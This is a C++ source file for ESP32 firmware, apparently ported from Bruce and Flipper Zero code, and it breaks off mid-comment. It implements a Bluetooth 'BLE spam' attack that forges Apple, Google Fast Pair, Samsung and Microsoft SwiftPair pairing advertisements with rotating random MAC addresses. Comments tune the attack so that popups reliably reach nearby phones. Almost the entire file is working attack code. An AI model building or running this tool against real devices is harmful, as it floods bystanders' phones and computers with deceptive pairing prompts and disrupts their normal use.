#include "ble_spam.h"
#include "display.h"
#include "mykeyboard.h"
#include "settings.h"
#include <NimBLEDevice.h>
#include <esp_bt.h>

// ---------------------------------------------------------------------------
// BLE spam - pick a target OS, everything else (which exact payload, MAC
// randomization) happens automatically, no per-device picker. Ported from the
// user-provided real Bruce firmware sources (modules/ble/ble_spam.* and
// apple_spam.*) to this project's NimBLE-Arduino 2.5.0 API - the reference
// builds against either NimBLE or Bluedroid depending on build config and
// aliases BLEDevice/BLEUUID/etc accordingly; this project only has NimBLE, so
// everything below uses the Nim-prefixed classes directly. esp_ble_tx_power_set
// is a controller-level ESP-IDF call (esp_bt.h) that works the same regardless
// of which BLE host stack sits above it, so it ports over unchanged. MAC
// randomization uses NimBLEDevice::setOwnAddr() (ble_hs_id_set_rnd under the
// hood), a plain HCI command - not esp_base_mac_addr_set(), which only takes
// effect on the next full controller init and would force a slow re-init per
// packet.
// ---------------------------------------------------------------------------

namespace {
    struct AppleDevice { const char* name; uint16_t device_id; };
    struct AppleAction { const char* name; uint8_t action_id; uint8_t flags; };
    enum class SpamOS { iOS, Android, Windows, Samsung, All };
}

// ====================== Apple Continuity: ProximityPair ======================
// Device-ID table verified against the reference Flipper Zero ble_spam app
// (Sor3nt/Flipper-Zero-ESP32-Port, applications/main/ble_spam/ble_spam_payloads.h,
// ble_spam_build_apple_proximity()) - this is what actually ships in the wild,
// not a guess. Byte layout for these lives in fillProximityPairTail() below.
static const AppleDevice kAppleDevices[] = {
    {"AirPods Pro",               0x0E20},
    {"AirPods Pro 2nd Gen",       0x1420},
    {"AirPods Pro 2nd Gen USB-C", 0x2420},
    {"AirPods 4 ANC",             0x2820},
    {"AirPods 4",                 0x2920},
    {"AirPods Max USB-C",         0x2B20},
    {"Beats Powerbeats Pro 2",    0x2C20},
    {"Beats Solo 3",              0x0620},
    {"AirPods Max",               0x0A20},
    {"Beats Flex",                0x1020},
    {"AirTag",                    0x0055},
    {"Hermes AirTag",             0x0030},
    {"AirPods",                   0x0220},
    {"AirPods 2nd Gen",           0x0F20},
    {"AirPods 3rd Gen",           0x1320},
    {"Powerbeats 3",              0x0320},
    {"Powerbeats Pro",            0x0B20},
    {"Beats Solo Pro",            0x0C20},
    {"Beats Studio Buds",         0x1120},
    {"Beats X",                   0x0520},
    {"Beats Studio 3",            0x0920},
    {"Beats Studio Pro",          0x1720},
    {"Beats Fit Pro",             0x1220},
    {"Beats Studio Buds+",        0x1620},
    {"Beats Solo 4",              0x2520},
    {"Beats Solo Buds",           0x2620},
    {"Powerbeats Fit",            0x2F20},
};
static const int kAppleDevicesCount = sizeof(kAppleDevices) / sizeof(kAppleDevices[0]);

// ====================== Apple Continuity: NearbyAction ======================
// Short (11-byte) "action modal" popups - continuity type 0x0F, distinct from
// (and much simpler than) the ProximityPair type 0x07 messages above. This
// project used to send these as fake 23-byte type-0x04 messages, which isn't
// the real NearbyAction format at all - replaced with the verified layout
// from the same reference (ble_spam_build_apple_nearby_action()).
static const AppleAction kAppleActions[] = {
    {"AppleTV AutoFill",        0x13, 0xC0},
    {"AppleTV Connecting...",   0x27, 0xC0},
    {"Join This AppleTV?",      0x20, 0xC0},
    {"AppleTV Audio Sync",      0x19, 0xC0},
    {"AppleTV Color Balance",   0x1E, 0xC0},
    {"Setup New iPhone",        0x09, 0xC0},
    {"Transfer Phone Number",   0x02, 0xC0},
    {"HomePod Setup",           0x0B, 0xC0},
    {"Setup New AppleTV",       0x01, 0xC0},
    {"Pair AppleTV",            0x06, 0xC0},
    {"HomeKit AppleTV Setup",   0x0D, 0xC0},
    {"AppleID for AppleTV?",    0x2B, 0xC0},
    {"Apple Watch",             0x05, 0xC0},
    {"Apple Vision Pro",        0x24, 0xC0},
    {"Connect to other Device", 0x2F, 0xC0},
    {"Software Update",         0x21, 0x40},
    {"Unlock with Apple Watch", 0x2E, 0xC0},
    {"AirDrop Sidecar",         0x25, 0xC0},
    {"Vision Pro Setup",        0x2C, 0xC0},
};
static const int kAppleActionsCount = sizeof(kAppleActions) / sizeof(kAppleActions[0]);

// ====================== Google Fast Pair model IDs ======================
// Real Google Fast Pair advertisements carry the 3-byte model ID as Service
// Data under UUID 0xFE2C, big-endian (see buildGoogle() below). Full 455-entry
// table straight from the reference Flipper Zero ble_spam app (see comment
// above kAppleDevices) - far more complete than the ~150-entry hand-picked
// subset this project had before.
static const uint32_t kFastPairModels[] = {
    0x72EF8D, 0x0E30C3, 0x00000D, 0x000007, 0x070000, 0x000008, 0x080000,
    0x000009, 0x090000, 0x00000B, 0x0A0000, 0x0B0000, 0x0C0000, 0x060000,
    0x000048, 0x000049, 0x480000, 0x490000, 0x000035, 0x350000, 0x001000,
    0x002000, 0x003000, 0x003001, 0x470000, 0xF00000, 0xF00400, 0x003B41,
    0x003D8A, 0x005BC3, 0x008F7D, 0x00A168, 0x00AA48, 0x00AA91, 0x00B727,
    0x00C95C, 0x00FA72, 0x0100F0, 0x011242, 0x013D8A, 0x01AA91, 0x01C95C,
    0x01E5CE, 0x01EEB4, 0x0200F0, 0x02AA91, 0x02C95C, 0x02D815, 0x02E2A9,
    0x035754, 0x035764, 0x038B91, 0x038F16, 0x039F8F, 0x03AA91, 0x03B716,
    0x03C95C, 0x03C99C, 0x03F5D4, 0x045754, 0x045764, 0x04AA91, 0x04C95C,
    0x050F0C, 0x052CC7, 0x0577B1, 0x057802, 0x0582FD, 0x058D08, 0x05A963,
    0x05A9BC, 0x05AA91, 0x05C95C, 0x06AE20, 0x06C197, 0x06C95C, 0x06D8FC,
    0x0744B6, 0x07A41C, 0x07C95C, 0x07F426, 0xF00200, 0x0102F0, 0xF00201,
    0x0202F0, 0xF00202, 0x0302F0, 0xF00203, 0x0402F0, 0xF00204, 0x0502F0,
    0xF00205, 0x0602F0, 0xF00206, 0x0702F0, 0xF00207, 0x0802F0, 0xF00208,
    0xF00209, 0xF0020A, 0xF0020B, 0xF0020C, 0xF0020D, 0xF0020E, 0xF0020F,
    0xF00210, 0xF00211, 0xF00212, 0xF00213, 0xF00214, 0xF00215, 0x02D886,
    0x02DD4F, 0x02F637, 0x038CC7, 0x04ACFC, 0x04AFB8, 0x054B2D, 0x05C452,
    0x0660D7, 0xF00300, 0x0003F0, 0xF00301, 0x0103F0, 0xF00302, 0x0203F0,
    0xF00303, 0x0303F0, 0xF00304, 0x0403F0, 0xF00305, 0x0503F0, 0xF00306,
    0x0603F0, 0xF00307, 0x0703F0, 0xF00308, 0x0803F0, 0xF00309, 0x0903F0,
    0x7C6CDB, 0x005EF9, 0xE2106F, 0xB37A62, 0xCD8256, 0xF52494, 0x718FA4,
    0x821F66, 0x92BBBD, 0xD446A7, 0x2D7A23, 0x72FB00, 0x00000A, 0x0001F0,
    0x000047, 0x000006, 0x0000F0, 0x0003F0, 0xDAE096, 0xA83C10, 0x9B7339,
    0x202B3D, 0x02D815, 0x1EE890, 0xE6E771, 0xCAB6B8, 0x9C3997, 0x9939BC,
    0xD7102F, 0xCA7030, 0x05AA91, 0x91AA05, 0x03AA91, 0x91AA03, 0x02AA91,
    0x91AA02, 0x038F16, 0x00AA91, 0x91AA00, 0xD6E870, 0x04AA91, 0x91AA04,
    0x01AA91, 0x91AA01, 0x109201, 0xDF271C, 0x532011, 0xDA5200, 0x0052DA,
    0x124366, 0x8D13B9, 0x1F5865, 0x641630, 0x8E5550, 0x21521D, 0xA7E52B,
    0xDF9BA4, 0x5BACD6, 0x8A31B7, 0xDADE43, 0x013D8A, 0x8A3D01, 0x8A3D00,
    0x003D8A, 0xD7E3EB, 0x0F0993, 0x213C8C, 0xDEE8C0, 0x9CE3C7, 0x994374,
    0x0DEC2B, 0xC7A267, 0x5CEE3C, 0x915CFA, 0x89BAD5, 0x8E1996, 0xA8CAAD,
    0x8D16EA, 0x9D7D42, 0xE4E457, 0x99F098, 0x8C4236, 0x9B9872, 0xDAD3A6,
    0x6BA5C3, 0x8C07D2, 0xDA4577, 0x8B0A91, 0xD5A59E, 0x9171BE, 0xC79B91,
    0xE750CE, 0xC8777E, 0xCAF511, 0xA8001A, 0xA7EF76, 0xD933A7, 0xC85D7A,
    0xA8F96D, 0x6C4DE5, 0x8CB05C, 0xC6936A, 0xA8A72A, 0xC7D620, 0xDFD433,
    0xE69877, 0x9B735A, 0xD9414F, 0x664454, 0xA8E353, 0xE09172, 0x0F232A,
    0x5BD6C9, 0x5C0C84, 0x9BC64D, 0x9C98DB, 0xA9394A, 0xA8C636, 0xCC5F29,
    0xD9964B, 0x9C0AF7, 0xC7FBCC, 0xA92498, 0x549547, 0xC9836A, 0xD654CD,
    0x9CF08F, 0x8AADAE, 0x8CAD81, 0x91BD38, 0x9AEEA4, 0xD6C195, 0x9CD0F3,
    0x5C4A7E, 0xDB8AC7, 0x92255E, 0x625740, 0x8E14D7, 0x917E46, 0x861698,
    0x1F181A, 0x9C6BC0, 0xC8162A, 0xE06116, 0xCCBB7E, 0xD8058C, 0x596007,
    0x9A408A, 0xD5B5F7, 0x0DC6BF, 0x855347, 0xA8A00E, 0x6B9304, 0x8BB0A0,
    0x8E4666, 0xE57363, 0x8BF79A, 0xE07634, 0x6B8C65, 0xA8845A, 0x21A04E,
    0x614199, 0x99D7EA, 0xD65F4E, 0xC7736C, 0x0ECE95, 0x8D5B67, 0x8B66AB,
    0x9ADB11, 0xC8E228, 0xD87A3E, 0x567679, 0x284500, 0xE6E8B8, 0x8C6B6A,
    0x8CD10F, 0xD8F4E8, 0xD5C6CE, 0xD6EE84, 0xA8658F, 0x989D0A, 0xE64CC6,
    0x5CC938, 0x5CC939, 0x5CC93A, 0x5CC93B, 0x5CC91E, 0x5CC91F, 0x5CC920,
    0x5CC921, 0x5CC922, 0x5CC923, 0x5CC924, 0x5CC925, 0x5CC926, 0x5CC927,
    0x0DC95C, 0x5CC90A, 0x5CC90B, 0x5CC90C, 0x5CC90D, 0x706908, 0x837980,
    0x5CC932, 0x5CC933, 0x5CC934, 0x5CC935, 0x5CC936, 0x5CC937, 0x5CC928,
    0x5CC929, 0x5CC92A, 0x5CC92B, 0x5CC92C, 0x5CC92D, 0x5CC92E, 0x5CC92F,
    0x5CC930, 0x5CC931, 0x5CC93C, 0x5CC93D, 0x5CC93E, 0x5CC93F, 0x5CC940,
    0x5CC941, 0x5CC942, 0x5CC943, 0x5CC944, 0x5CC945, 0x0EC95C, 0x5CC90E,
    0x5CC90F, 0x5CC910, 0x5CC911, 0x5CC912, 0x5CC913, 0x5CC914, 0x5CC915,
    0x5CC916, 0x5CC917, 0x5CC918, 0x5CC919, 0x5CC91A, 0x5CC91B, 0x5CC91C,
    0x5CC91D, 0xCB529D, 0x9CB881, 0xE020C1, 0xCB2FE7, 0xDEDD6F, 0xDA0F83,
    0xDF4B02, 0x91DABC, 0xE5B91B, 0x20CC2C, 0xC6EC5F, 0x9CEFD1, 0xC878AA,
    0xDEC04C, 0xE57B57, 0xCC93A5, 0xDF01E3, 0xDF42DE, 0x9128CB, 0xDE577F,
    0x6AD226, 0x8B5A7B, 0xD69B2B, 0x6C42C0, 0x997B4A, 0xC6ABEA, 0x5C0206,
    0x9D00A6, 0xCB093B, 0x8A8F23, 0xE5B4B0, 0xDE215D, 0xC69AFD, 0x0E138D,
    0x20A19B, 0x5BA9B5, 0xA88B69, 0x5C7CDC, 0x9CB5F3, 0xD8F3BA, 0x0F2D16,
    0x5C4833, 0x99C87B, 0xDC5249, 0xDEF234, 0x9C888B, 0x9A9BDD, 0xD820EA,
    0x1E955B, 0x9BE931, 0xDEEA86, 0xD90617, 0xC8C641, 0x612907, 0x913B0C,
    0x9DB896, 0x8C1706, 0xE5E2E9, 0x00000C, 0x0577B1, 0x05A9BC, 0xDA9B43,
    0xE6B2D4, 0x9B4B6A, 0xA7C128, 0xB8D241, 0xC9E352, 0xF1A234, 0xD2B345,
};
static const int kFastPairModelsCount = sizeof(kFastPairModels) / sizeof(kFastPairModels[0]);

// ====================== Samsung Easy Setup device tables ======================
static const uint8_t kSamsungWatchIds[] = {
    0x1A,0x01,0x02,0x03,0x04,0x05,0x06,0x07,0x08,0x09,0x0A,0x0B,0x0C,
    0x11,0x12,0x13,0x14,0x15,0x16,0x17,0x18,
    0x1B,0x1C,0x1D,0x1E,0x20,
    0x21,0x22,0x23,0x24,0x25,0x26,0x27,0x28,0x29,0x2A,
    0x30,0x31,0x32,0x33,0x34,0x35,
    0x40,0x41,0x42,
    0x60,0x61,0x62,
};
static const int kSamsungWatchCount = sizeof(kSamsungWatchIds) / sizeof(kSamsungWatchIds[0]);

struct SamsungBudsColor { uint8_t r, g, b; };
static const SamsungBudsColor kSamsungBudsColors[] = {
    {0xEE,0x7A,0x0C}, {0x9D,0x17,0x00}, {0x39,0xEA,0x48}, {0xA7,0xC6,0x2C},
    {0x85,0x01,0x16}, {0x3D,0x8F,0x41}, {0x3B,0x6D,0x02}, {0xAE,0x06,0x3C},
    {0xB8,0xB9,0x05}, {0xEA,0xAA,0x17}, {0xD3,0x07,0x04}, {0x9D,0xB0,0x06},
    {0x10,0x1F,0x1A}, {0x85,0x96,0x08}, {0x8E,0x45,0x03}, {0x2C,0x67,0x40},
    {0x3F,0x67,0x18}, {0x42,0xC5,0x19}, {0xAE,0x07,0x3A}, {0x01,0x17,0x16},
    {0x12,0x34,0x56}, {0x65,0x43,0x21}, {0x78,0x9A,0xBC}, {0xDE,0xF1,0x23},
    {0x45,0x67,0x89}, {0xAB,0xC1,0x23}, {0x32,0x16,0x54}, {0x98,0x76,0x54},
    {0x65,0x49,0x87}, {0x32,0x19,0x87},
};
static const int kSamsungBudsColorsCount = sizeof(kSamsungBudsColors) / sizeof(kSamsungBudsColors[0]);

// ====================== Microsoft SwiftPair device names ======================
static const char* kSwiftPairNames[] = {
    "Windows Protocol", "DLL Missing", "Download Windows 12",
    "Microsoft Bluetooth Keyboard", "Microsoft Arc Mouse",
    "Microsoft Surface Ergonomic Keyboard", "Microsoft Surface Precision Mouse",
    "Microsoft Modern Mobile Mouse", "Microsoft Surface Mobile Mouse",
    "Microsoft Surface Headphones", "Microsoft Surface Laptop",
    "Microsoft Surface Pro", "Microsoft Surface Duo",
    "Microsoft Xbox Wireless Controller", "Microsoft Surface Earbuds",
    "Microsoft Surface Go", "Microsoft Surface Studio", "Microsoft Surface Book",
    "Microsoft Surface Hub", "Microsoft Surface Pen", "Microsoft Surface Dial",
    "Microsoft Surface Slim Pen", "Microsoft Surface Dock",
    "Microsoft Surface Thunderbolt Dock", "Microsoft Surface Audio",
    "Free VPN", "Your Mom's PC", "Your Dad's iPhone", "404 Device Not Found",
    "Blue Screen of Death", "Installing Windows 99...", "Virus.exe",
    "Trojan Horse", "Neighbor's Wi-Fi", "Pirated Windows", "Keyboard for Cats",
    "Mouse for Dogs", "Pizza Delivery Drone", "Smart Fridge", "Smart Light Bulb",
    "RoboVac 3000", "Google Eye", "Apple iPot", "Samsung Smart Toaster",
    "PlayStation 10", "Xbox Infinite", "Nintendo Switch Pro Max",
    "AI Calculator", "Time Travel Watch", "Cyber Sock", "USB Breadbox",
    "Bluetooth Fork", "Wi-Fi Toothbrush", "Quantum Toaster", "Meme Dispenser",
};
static const int kSwiftPairNameCount = sizeof(kSwiftPairNames) / sizeof(kSwiftPairNames[0]);

static const char* kSwiftPairHeadphoneNames[] = {
    "BT Headset", "Stereo HP", "Wireless HP", "Audio HP", "Music HP",
    "Sound HP", "Bass HP", "BT Audio", "BT Stereo", "Air HP", "Mini HP",
    "Pro HP", "Ultra HP", "Max HP", "Lite HP", "Neo HP", "Echo HP",
    "Pulse HP", "Wave HP", "Noise HP", "Clear HP", "Prime HP", "Core HP",
    "Flex HP", "Zoom HP", "Sync HP", "Nova HP", "Aura HP", "Spark HP",
};
static const int kSwiftPairHeadphoneCount = sizeof(kSwiftPairHeadphoneNames) / sizeof(kSwiftPairHeadphoneNames[0]);

// ====================== Apple Continuity: builders ======================
// Real ProximityPair (AirPods/Beats-family, continuity type 0x07) broadcasts
// carry a chunk of "random-looking" bytes that differ on every single packet
// a real device sends, plus a handful of bytes that stay fixed. Static,
// byte-identical payloads get silently ignored/deduped by iOS - this
// project's packets used to be exactly that (fixed arrays, only the MAC
// rotated), which is very likely why AirPods-style popups landed unreliably.
// Layout verified against the reference Flipper Zero ble_spam app's own
// ble_spam_build_apple_proximity() (Sor3nt/Flipper-Zero-ESP32-Port,
// applications/main/ble_spam/ble_spam_payloads.h).
static NimBLEAdvertisementData buildAppleProximity(uint16_t deviceId, uint8_t prefix) {
    NimBLEAdvertisementData adv;
    uint8_t packet[31];
    int i = 0;
    packet[i++] = 0x1e; packet[i++] = 0xff; packet[i++] = 0x4c; packet[i++] = 0x00;
    packet[i++] = 0x07;               // continuity type: ProximityPair
    packet[i++] = 0x19;               // payload size (25)
    packet[i++] = prefix;             // 0x07 = new device popup, 0x01 = "Not Your Device"
    packet[i++] = (uint8_t)(deviceId >> 8);
    packet[i++] = (uint8_t)(deviceId & 0xFF);
    packet[i++] = 0x55;               // status - fixed
    for (int k = 0; k < 3; k++) packet[i++] = random(256); // battery - random
    packet[i++] = 0x00;               // color - fixed
    packet[i++] = 0x00;               // reserved - fixed
    for (int k = 0; k < 16; k++) packet[i++] = random(256); // "encrypted" tail - random
    adv.addData(packet, sizeof(packet));
    return adv;
}

// Plain random() can (and, often enough to notice, does) pick the same
// device/model two or three bursts in a row - wasted airtime resending an
// identical popup a phone already just saw. A same-as-last-only check used to
// guard against that; widened to a 5-deep recent-history ring per table so a
// device/model can't resurface until at least 5 others have gone out first,
// which reads as noticeably more varied over a session than "just not
// twice-in-a-row".
constexpr int kRecentWindow = 5;

struct RecentPicks {
    int idx[kRecentWindow] = {-1, -1, -1, -1, -1};
    int count = 0;
    int head  = 0;
};

static bool inRecent(const RecentPicks &r, int val) {
    for (int i = 0; i < r.count; i++) if (r.idx[i] == val) return true;
    return false;
}

static int pickAvoidingRecent(int total, RecentPicks &r) {
    if (total <= 1) return 0;
    int idx, guard = 0;
    do { idx = random(total); } while (inRecent(r, idx) && ++guard < 20);
    r.idx[r.head] = idx;
    r.head = (r.head + 1) % kRecentWindow;
    if (r.count < kRecentWindow) r.count++;
    return idx;
}

namespace {
    RecentPicks recentAppleDevice;
    RecentPicks recentFastPair;
}

static NimBLEAdvertisementData buildApplePairPopup(String &label) {
    const AppleDevice &dev = kAppleDevices[pickAvoidingRecent(kAppleDevicesCount, recentAppleDevice)];
    label = dev.name;
    return buildAppleProximity(dev.device_id, 0x07);
}

static NimBLEAdvertisementData buildAppleNotYourDevice(String &label) {
    const AppleDevice &dev = kAppleDevices[pickAvoidingRecent(kAppleDevicesCount, recentAppleDevice)];
    label = String(dev.name) + " (Not Yours)";
    return buildAppleProximity(dev.device_id, 0x01);
}

// NearbyAction (Action Modal) - continuity type 0x0F, 11 bytes total. Distinct
// from (and much simpler than) ProximityPair above. This project used to send
// these as fake 23-byte type-0x04 messages, which isn't the real format at
// all - now matches ble_spam_build_apple_nearby_action() from the same
// reference.
static NimBLEAdvertisementData buildAppleNearbyAction(String &label) {
    NimBLEAdvertisementData adv;
    const AppleAction &act = kAppleActions[random(kAppleActionsCount)];
    label = act.name;
    uint8_t packet[11];
    int i = 0;
    packet[i++] = 0x0A; packet[i++] = 0xff; packet[i++] = 0x4c; packet[i++] = 0x00;
    packet[i++] = 0x0F;          // continuity type: NearbyAction
    packet[i++] = 0x05;          // payload size (5)
    packet[i++] = act.flags;
    packet[i++] = act.action_id;
    for (int k = 0; k < 3; k++) packet[i++] = random(256); // random auth tag
    adv.addData(packet, sizeof(packet));
    return adv;
}

// ====================== Samsung Easy Setup: builders ======================
// Buds: 31-byte payload with an RGB case color plus a trailing *truncated*
// second manufacturer record - Android's Galaxy Wearable stack won't raise
// the popup without that trailer, per the reference implementation.
static NimBLEAdvertisementData buildSamsungBuds(String &label) {
    NimBLEAdvertisementData adv;
    const SamsungBudsColor &c = kSamsungBudsColors[random(kSamsungBudsColorsCount)];
    label = "Galaxy Buds";
    uint8_t packet[31] = {
        0x1B,0xFF,0x75,0x00,0x42,0x09,0x81,0x02,
        0x14,0x15,0x03,0x21,0x01,0x09,
        c.r, c.g, 0x01, c.b,
        0x06,0x3C,0x94,0x8E,0x00,0x00,0x00,0x00,0xC7,0x00,
        0x10,0xFF,0x75, // trailing truncated record: length=16 claimed, only 2 data bytes present
    };
    adv.addData(packet, sizeof(packet));
    return adv;
}

static NimBLEAdvertisementData buildSamsungWatch(String &label) {
    NimBLEAdvertisementData adv;
    uint8_t watchId = kSamsungWatchIds[random(kSamsungWatchCount)];
    label = "Galaxy Watch";
    // 18 bytes total, so the AD length byte is 0x0E (14 bytes follow it) -
    // this project's old array claimed 0x0F (15) while only 14 followed, a
    // malformed length matching the same class of bug the AppleJuice packet
    // had before.
    uint8_t packet[18] = {
        0x02,0x01,0x06,                             // AD flags
        0x0E,0xFF,0x75,0x00,
        0x01,0x00,0x02,0x00,0x01,0x01,0xFF,0x00,0x00,0x43,
        watchId
    };
    adv.addData(packet, sizeof(packet));
    return adv;
}

static NimBLEAdvertisementData buildSamsung(String &label) {
    return random(2) ? buildSamsungWatch(label) : buildSamsungBuds(label);
}

// ====================== Google Fast Pair: builder ======================
static NimBLEAdvertisementData buildGoogle(String &label) {
    NimBLEAdvertisementData adv;
    uint32_t model = kFastPairModels[pickAvoidingRecent(kFastPairModelsCount, recentFastPair)];
    char hex[8];
    snprintf(hex, sizeof(hex), "%06lX", (unsigned long)model);
    label = String("Fast Pair ") + hex;
    uint8_t packet[14] = {
        0x03,0x03,0x2C,0xFE,0x06,0x16,0x2C,0xFE,
        (uint8_t)((model >> 16) & 0xFF),
        (uint8_t)((model >> 8) & 0xFF),
        (uint8_t)(model & 0xFF),
        0x02,0x0A,(uint8_t)(random(120) - 100)
    };
    adv.addData(packet, sizeof(packet));
    return adv;
}

// ====================== Microsoft SwiftPair: builders ======================
// Two distinct header shapes: "normal" devices get a plain SwiftPair beacon;
// the headphone variant carries an extra GUID-like sequence that's what
// actually gets Windows to show the headphone icon instead of a generic one.
static NimBLEAdvertisementData buildSwiftPairNormal(String &label) {
    NimBLEAdvertisementData adv;
    const char* name = kSwiftPairNames[random(kSwiftPairNameCount)];
    label = name;
    size_t nameLen = strlen(name);
    if (nameLen > 24) nameLen = 24;
    uint8_t packet[7 + 24];
    int i = 0;
    packet[i++] = (uint8_t)(nameLen + 6);
    packet[i++] = 0xFF;
    packet[i++] = 0x06; packet[i++] = 0x00;
    packet[i++] = 0x03; packet[i++] = 0x00; packet[i++] = 0x80;
    memcpy(&packet[i], name, nameLen); i += nameLen;
    adv.addData(packet, i);
    return adv;
}

static NimBLEAdvertisementData buildSwiftPairHeadphone(String &label) {
    NimBLEAdvertisementData adv;
    const char* name = kSwiftPairHeadphoneNames[random(kSwiftPairHeadphoneCount)];
    label = String(name) + " (Headset)";
    size_t nameLen = strlen(name);
    if (nameLen > 15) nameLen = 15;
    uint8_t packet[16 + 15];
    int i = 0;
    packet[i++] = (uint8_t)(nameLen + 15);
    packet[i++] = 0xFF;
    packet[i++] = 0x06; packet[i++] = 0x00;
    packet[i++] = 0x03; packet[i++] = 0x01; packet[i++] = 0x80;
    packet[i++] = 0xD7; packet[i++] = 0x2F; packet[i++] = 0xD2;
    packet[i++] = 0xF4; packet[i++] = 0x61; packet[i++] = 0xE4;
    packet[i++] = 0x04; packet[i++] = 0x04; packet[i++] = 0x00;
    memcpy(&packet[i], name, nameLen); i += nameLen;
    adv.addData(packet, i);
    return adv;
}

static NimBLEAdvertisementData buildMicrosoft(String &label) {
    return random(2) ? buildSwiftPairNormal(label) : buildSwiftPairHeadphone(label);
}

// ---------------------------------------------------------------------------
// Advertising plumbing: the BT controller/host is brought up ONCE per spam
// session (bleSpamStart/bleSpamStop), not per packet. Per-packet we only
// rotate the random address (ble_hs_id_set_rnd via NimBLEDevice::setOwnAddr,
// a plain HCI command) and toggle advertising start/stop - both cheap GAP
// calls - instead of tearing down and reinitializing the whole BLE stack.
// A prior version called NimBLEDevice::init()/deinit(true) around every
// single packet, which re-inits the BT controller each time and capped
// throughput at ~2-3 packets/sec, far too slow for popups to reliably land
// in nearby phones' scan windows.
// ---------------------------------------------------------------------------
static NimBLEAdvertising* pAdvertising = nullptr;
static bool spamSessionActive = false;

// ====================== Speed / TX power settings ======================
// Both are user-adjustable from the OS picker screen (see bleSpamMenu) so a
// session that isn't landing popups reliably can be retuned without a
// firmware rebuild.
enum class SpamSpeed { Fast, Normal, Slow };
static SpamSpeed gSpeed = SpamSpeed::Normal;

static const char* speedLabel(SpamSpeed s) {
    switch (s) { case SpamSpeed::Fast: return "Fast"; case SpamSpeed::Slow: return "Slow"; default: return "Normal"; }
}

// How long a single identity+MAC stays on the air before switching. This is
// the actual fix for "it lands once and then nothing": at the old fixed 30ms
// (~1 advertising event at a 20-25ms interval), a phone's duty-cycled BLE
// scanner had to have its scan window open at that exact instant to ever see
// the packet at all - if it didn't, that identity was already gone. Holding
// the same identity up for several advertising events in a row (Normal/Slow)
// gives a passively-scanning phone multiple chances to catch it before we
// move on, much closer to how a real accessory continuously beacons.
static uint32_t dwellMsFor(SpamSpeed s) {
    switch (s) {
        case SpamSpeed::Fast:   return 30;
        case SpamSpeed::Slow:   return 160;
        default /* Normal */:   return 90;
    }
}

enum class SpamPower { Low, Med, High };
static SpamPower gPower = SpamPower::High;

static const char* powerLabel(SpamPower p) {
    switch (p) { case SpamPower::Low: return "Low"; case SpamPower::Med: return "Med"; default: return "High"; }
}

static esp_power_level_t powerLevelFor(SpamPower p) {
    switch (p) {
        case SpamPower::Low: return ESP_PWR_LVL_N0;  // 0 dBm
        case SpamPower::Med: return ESP_PWR_LVL_P3;  // +3 dBm
        default:             return ESP_PWR_LVL_P9;  // +9 dBm, previous fixed value
    }
}

static void randomizeBleMac() {
    uint8_t mac[6];
    for (int i = 0; i < 6; i++) mac[i] = (uint8_t)random(256);
    mac[0] = (mac[0] & 0xFE) | 0x02; // locally-administered, unicast
    NimBLEDevice::setOwnAddr(mac);
}

static void bleSpamStart() {
    NimBLEDevice::init("");
    NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM);
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, powerLevelFor(gPower));

    pAdvertising = NimBLEDevice::getAdvertising();
    // Real ProximityPair/Fast Pair/SwiftPair/Samsung beacons all go out as
    // non-connectable advertisements (ADV_NONCONN_IND). NimBLE's default
    // conn_mode here is BLE_GAP_CONN_MODE_UND (connectable, ADV_IND) because
    // this build also has the peripheral role enabled for other features -
    // leaving that default on meant every spam packet advertised as a
    // connectable device, a PDU shape real popups never use, which is very
    // likely why this landed inconsistently on real phones.
    pAdvertising->setConnectableMode(BLE_GAP_CONN_MODE_NON);
    NimBLEAdvertisementData scanResp;
    pAdvertising->setScanResponseData(scanResp);
    spamSessionActive = true;
}

void bleSpamStop() {
    if (pAdvertising) {
        pAdvertising->stop();
        pAdvertising = nullptr;
    }
    if (spamSessionActive && NimBLEDevice::isInitialized()) NimBLEDevice::deinit(true);
    spamSessionActive = false;
}

// Returns false if the controller rejected the advertising parameters (e.g.
// an invalid interval) - the caller needs this to tell "sent" from "silently
// dropped", which the interval-floor bug below made painfully clear.
// dwellMs keeps this exact identity+MAC broadcasting for multiple real
// advertising events instead of a single shot - see dwellMsFor() above.
static bool advertiseOnce(NimBLEAdvertisementData &advData, uint32_t dwellMs) {
    randomizeBleMac();
    advData.setFlags(0x06);
    // 32-40 units (20-25ms), +/- a small jitter each burst so every identity's
    // timing looks a little different rather than mechanically identical.
    // 32 (0x20) is a hard floor, not a tuning choice: ble_gap_adv_start()
    // validates itvl_min against BLE_HCI_ADV_ITVL_MIN (nimble/host/src/ble_gap.c)
    // and returns BLE_HS_EINVAL below it, which silently fails to start
    // advertising at all - a previous "optimization" set this to 20 to shave
    // a few ms and broke spam completely (start()'s return value wasn't
    // checked, so the packet counter kept climbing while literally nothing
    // went out over the air).
    uint16_t minItvl = 32 + (uint16_t)(random(3) * 4); // 32, 36 or 40
    pAdvertising->setMinInterval(minItvl);
    pAdvertising->setMaxInterval(minItvl + 8);
    pAdvertising->stop();
    pAdvertising->setAdvertisementData(advData);
    bool ok = pAdvertising->start();
    delay(dwellMs);
    return ok;
}

// os: which vendor to build for (never SpamOS::All - that's resolved by the
// caller into a concrete OS first via round-robin, see spamLoop()).
// label: filled with a human-readable name of whatever got picked, so the
// spam screen can show exactly what just went out instead of a black box.
static NimBLEAdvertisementData buildPayloadFor(SpamOS os, String &label) {
    switch (os) {
        case SpamOS::iOS: {
            int pick = random(3);
            if (pick == 0) return buildApplePairPopup(label);
            if (pick == 1) return buildAppleNotYourDevice(label);
            return buildAppleNearbyAction(label);
        }
        case SpamOS::Android: return buildGoogle(label);
        case SpamOS::Windows: return buildMicrosoft(label);
        case SpamOS::Samsung: return buildSamsung(label);
        default: label = ""; return NimBLEAdvertisementData();
    }
}

// One accent color for every entry - whatever the user's selected theme is
// (FGCOLOR) - instead of a fixed per-OS rainbow that clashed with it.
static uint16_t osColor(SpamOS /*os*/) {
    return FGCOLOR;
}

// Breathing "still transmitting" dot - same technique as the NRF24 jammer
// screens' TX pulse, so a running spam session never looks frozen.
static void drawSpamPulse(int x, int y, uint32_t nowMs) {
    uint8_t breathe = (uint8_t)(255 * (0.5 + 0.5 * sin(nowMs / 300.0)));
    tft.fillCircle(x, y, 3, blend565(BGCOLOR, TFT_RED, 80 + breathe / 2));
}

// Deterministic vendor rotation for SpamOS::All - iOS, Android, Windows,
// Samsung, iOS, ... A pure random pick here (the old behaviour) can go on
// streaks that spend many bursts in a row on the same vendor purely by luck,
// leaving the other three sitting idle while their independent popup
// cooldowns never even get exercised. Round-robin guarantees every vendor's
